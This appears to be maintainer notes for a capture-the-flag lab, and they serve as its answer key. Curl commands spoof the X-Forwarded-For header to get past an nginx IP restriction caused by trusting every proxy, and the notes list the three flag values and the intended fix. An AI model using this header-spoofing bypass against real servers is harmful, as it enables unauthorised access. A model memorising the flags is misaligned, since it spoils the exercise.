# Maintainer notes

## Solution

``` bash
curl -si http://127.0.0.1:8080/office/ | head -1                         # 403
curl -s -H 'X-Forwarded-For: 10.1.2.3' http://127.0.0.1:8080/office/
curl -s -H 'X-Forwarded-For: 10.1.2.3' http://127.0.0.1:8080/office/minutes.txt
curl -s -H 'X-Forwarded-For: 10.1.2.3' http://127.0.0.1:8080/office/keys.txt
```

-   `office-index`: `HACKIN{a95fb325856948aff7988da59b904735}` on the office index.
-   `office-minutes`: `HACKIN{3fef395586cde57b946d96b2ae4dce2e}` in `minutes.txt`.
-   `office-keys`: `HACKIN{4a189b03fd0c8e7b0f40f287c0b86cee}` in `keys.txt`.

`set_real_ip_from 0.0.0.0/0` makes nginx accept `X-Forwarded-For` from every address.

## Security note

The addresses and tags are made up. The lab's proxy is the only server. nginx runs as
uid 101 with a read-only root filesystem, no capabilities, and no network route. The
defensive partner `advanced-nginx-trust-boundaries-001` covers the repair: trust only the
proxies that are known, and use the address of the connection otherwise.
